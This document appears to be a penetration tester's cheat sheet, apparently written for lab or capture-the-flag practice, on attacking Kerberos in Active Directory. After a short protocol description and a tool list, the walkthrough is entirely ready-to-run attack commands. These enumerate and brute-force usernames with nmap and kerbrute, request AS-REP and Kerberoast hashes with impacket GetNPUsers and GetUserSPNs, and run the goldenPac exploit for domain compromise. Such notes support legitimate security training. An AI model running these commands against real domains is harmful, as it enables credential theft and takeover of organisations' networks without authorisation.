# Description
[Kerberos](https://en.wikipedia.org/wiki/Kerberos_(protocol)) is an authentication protocol, not authorization. In other words, it allows to identify each user, who provides a secret password, however, it does not validates to which resources or services can this user access. Kerberos is used in Active Directory. In this platform, Kerberos provides information about the privileges of each user, but it is responsibility of each service to determine if the user has access to its resources.

[Kerberos cheatsheet](https://gist.github.com/TarlogicSecurity/2f221924fef8c14a1d8e29f3cb5c5c4a)

# Objective
Find out usernames and credentials. Also check for known vulnerabilities to be exploited.

# Tools
[kerbrute](https://github.com/ropnop/kerbrute)

[impacket](https://github.com/SecureAuthCorp/impacket), [impacket scripts (kali)](https://www.kali.org/tools/impacket-scripts/)

[impacket SecureAuth](https://www.secureauth.com/labs/open-source-tools/impacket/)


# Walkthrough

## Enumerate users
`nmap -p 88 --script krb5-enum-users --script-args krb5-enum-users.realm='domain.com' 10.10.10.179`

`impacket-GetNPUsers domain.com/ -dc-ip 10.10.10.179 -request`

`impacket-GetNPUsers -dc-ip 10.10.10.179 -no-pass domain.com/username`

`impacket-GetUserSPNs domain.com/username:password -dc-ip 10.10.10.179 -request`
if clock skew too great → ntpdate 10.10.10.179

`impacket-goldenPac -dc-ip 10.10.10.179 -target-ip 10.10.10.179 domain.com/username@sub.domain.com`

## Bruteforce users

`/home/kali/go/bin/kerbrute userenum -d domain.com /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt --dc 10.10.10.179`

`for user in $(cat users.txt); do impacket-GetNPUsers -no-pass -dc-ip 10.10.10.179 domain.com/${user} | grep -v Impacket; done`

`impacket-GetNPUsers domain.com/ -no-pass -usersfile users.txt -dc-ip 10.10.10.179 | grep -v 'KDC_ERR_C_PRINCIPAL_UNKNOWN'`

